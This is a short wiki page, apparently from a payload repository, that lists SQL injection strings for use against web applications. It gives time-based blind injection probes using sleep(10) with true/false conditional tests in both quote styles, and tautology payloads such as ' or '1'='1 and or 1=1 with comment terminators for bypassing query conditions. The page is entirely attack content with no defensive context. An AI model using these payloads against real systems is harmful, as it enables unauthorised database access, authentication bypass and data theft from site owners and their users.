Welcome to the SQL-payloads wiki!


1'+and+sleep(10)+--+  -- Basic injection to detect sqli
1'+and+if(1=1, sleep(10), null)+--+  -- Returns True  ( page load is approx 10 sec)
1'+and+if(1=0, sleep(10), null)+--+   -- Returns False (page load is almost instant)

1"+and+sleep(10)+--+  -- Basic injection to detect sqli
1"+and+if(1=1, sleep(10), null)+--+  -- Returns True  ( page load is approx 10 sec)
1"+and+if(1=0, sleep(10), null)+--+  -- Returns False (page load is almost instant)

' or '1'='1 Will work nicely.   id = ' ' or '1'='1 ' LIMIT 0,1
' or 1=1 --+ Will also work.   id = ' ' or 1=1 --+  ' commented out
' or 1=1 # will also work.       id = ' ' or 1=1 # ' commented out

or 1=1  Will work nicely.   id =   or 1=1  LIMIT 0,1
or 1=1 --+ Will also work. id =   or 1=1 --+ 
or 1=1 # Will also work.    id =   or 1=1 #